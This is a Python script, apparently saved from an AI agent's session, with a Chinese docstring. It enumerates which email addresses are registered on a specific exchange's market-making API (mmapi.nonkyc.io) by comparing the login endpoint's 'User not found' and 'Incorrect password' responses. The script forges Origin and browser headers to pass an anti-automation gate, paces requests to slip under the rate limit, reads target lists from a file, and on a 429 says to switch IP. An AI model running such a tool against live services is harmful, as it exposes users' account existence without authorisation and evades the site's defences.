<contents of /opt/artex/data/sessions/conv-1593/nonkyc_mmapi_login_email_enum.py>

#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
mmapi.nonkyc.io (mm / OhoTradingBot 白标) POST /api/user/login
未认证「登录失败文案差异」邮箱存在性枚举预言机 —— 复现脚本

判据（逐字节稳定，2026-11-19 实测）:
  未注册邮箱 -> HTTP 400, 56B, {"success":false,"message":"User not found","data":null}
  已注册邮箱 -> HTTP 400, 60B, {"success":false,"message":"Incorrect password","data":null}

前置/约束:
  * 必须带 Origin: https://mm.nonkyc.io （反自动化门禁；否则易被拦）
  * Content-Type: application/json
  * 端点按出口 IP 有突发桶：约 7 次 / 1h，超限返回 429 + retry-after≈3600
    => 串行、间隔 >= 8s、单轮 <= 5 次。脚本默认 --interval 9 --max 5 并在 429 时立即停。
  * 该端点无邮箱格式校验（"notanemail" 也回 User not found），不能靠格式校验做前置判断。
  * 不建议走录制/改写型 HTTP 代理：会让两态同形 -> 假阴性。默认 trust_env=False 直连，
    需要代理时显式 --proxy。

用法:
  python3 nonkyc_mmapi_login_email_enum.py \
      --email a@x.invalid --email target@nonkyc.io        # 负控 + 候选
  python3 nonkyc_mmapi_login_email_enum.py --emails-file cand.txt --interval 9

负控纪律:
  * 第一次请求必须是随机不可达邮箱（如 artx_<rand>@example.invalid），确认基线是 56B/User not found；
    若基线本身不是 56B/User not found，整轮结论作废（可能被 WAF 顶替/代理改包/端点改版）。
  * 另加一个「随机 @目标域名」地址（如 artx_<rand>@nonkyc.io）排除按域名返回 Incorrect password 的假阳性。
  * 判 REGISTERED 前，最好有一个 ground truth：主站确认注册过的账号在同端点应回 Incorrect password。
    注意白标账户库与主站账户集并不完全同一（实测主站已注册账号在 mm 中可能 User not found）。
"""

import argparse
import hashlib
import json
import os
import sys
import time
import urllib.request
import urllib.error

DEFAULT_HOST = "https://mmapi.nonkyc.io"
DEFAULT_ORIGIN = "https://mm.nonkyc.io"
LOGIN_PATH = "/api/user/login"

MSG_USER_NOT_FOUND = "User not found"
MSG_BAD_PASSWORD = "Incorrect password"


def make_opener(proxy):
    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    else:
        handlers.append(urllib.request.ProxyHandler({}))  # 忽略环境变量代理
    return urllib.request.build_opener(*handlers)


def probe(opener, host, origin, email, password, timeout=30):
    url = host.rstrip("/") + LOGIN_PATH
    body = json.dumps({"email": email, "password": password}).encode()
    req = urllib.request.Request(url, data=body, method="POST", headers={
        "Host": host.split("://", 1)[1].split("/")[0],
        "Origin": origin,
        "Referer": origin + "/",
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    })
    t0 = time.time()
    try:
        with opener.open(req, timeout=timeout) as r:
            status, raw, hdrs = r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        status, raw, hdrs = e.code, e.read(), dict(e.headers)
    except Exception as e:
        return {"email": email, "error": repr(e)}
    dt = time.time() - t0
    text = raw.decode("utf-8", "replace")
    try:
        msg = (json.loads(text) or {}).get("message")
    except Exception:
        msg = None
    if status == 429:
        verdict = "RATE_LIMITED"
    elif status == 400 and msg == MSG_BAD_PASSWORD:
        verdict = "REGISTERED"
    elif status == 400 and msg == MSG_USER_NOT_FOUND:
        verdict = "NOT_FOUND"
    else:
        verdict = "UNKNOWN"
    return {
        "email": email,
        "status": status,
        "bytes": len(raw),
        "sha16": hashlib.sha256(raw).hexdigest()[:16],
        "message": msg,
        "verdict": verdict,
        "retry_after": hdrs.get("retry-after") or hdrs.get("Retry-After"),
        "cf_ray": hdrs.get("cf-ray") or hdrs.get("CF-Ray"),
        "elapsed_ms": int(dt * 1000),
        "body": text[:400],
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=DEFAULT_HOST)
    ap.add_argument("--origin", default=DEFAULT_ORIGIN)
    ap.add_argument("--email", action="append", default=[])
    ap.add_argument("--emails-file")
    ap.add_argument("--interval", type=float, default=9.0, help="两次请求间隔秒，>=8 才安全")
    ap.add_argument("--max", type=int, default=5, help="单轮请求上限，建议 <=5")
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--outdir", default=".")
    args = ap.parse_args()

    emails = list(args.email)
    if args.emails_file:
        with open(args.emails_file, encoding="utf-8") as f:
            emails += [ln.strip() for ln in f if ln.strip()]
    if not emails:
        em = "artx_%08x@example.invalid" % (int(time.time()) & 0xFFFFFFFF)
        emails = [em]
        print("[*] 未给候选，仅做基线负控: %s" % em, file=sys.stderr)

    if args.interval < 8:
        print("[!] interval < 8s，桶约 7 次/1h，很可能 429；已按 8s 执行", file=sys.stderr)
        args.interval = 8.0

    os.makedirs(args.outdir, exist_ok=True)
    opener = make_opener(args.proxy)

    results = []
    for i, em in enumerate(emails, 1):
        if i > args.max:
            print("[*] 达到 --max=%d，停止（保护突发桶）" % args.max, file=sys.stderr)
            break
        r = probe(opener, args.host, args.origin, em, "Wrong!aa%06d" % i)
        results.append(r)
        print(json.dumps(r, ensure_ascii=False))
        with open(os.path.join(args.outdir, "b_%02d.txt" % i), "w", encoding="utf-8") as f:
            json.dump(r, f, ensure_ascii=False, indent=2)
        if r.get("error"):
            continue
        if r["verdict"] == "RATE_LIMITED":
            print("[!] 429 触发，retry-after=%s，立刻停手换 IP/等窗口" % r["retry_after"], file=sys.stderr)
            break
        if i < min(len(emails), args.max):
            time.sleep(args.interval)

    # 基线自检
    base = results[0] if results else None
    if base and base.get("verdict") not in (None, "NOT_FOUND") and not base.get("error"):
        print("[!] 基线负控未得到 NOT_FOUND(56B/User not found)，结论作废，检查 Origin/代理/端点改版",
              file=sys.stderr)

    reg = [r["email"] for r in results if r.get("verdict") == "REGISTERED"]
    print("\n[+] REGISTERED: %s" % (", ".join(reg) if reg else "(none)"))


if __name__ == "__main__":
    main()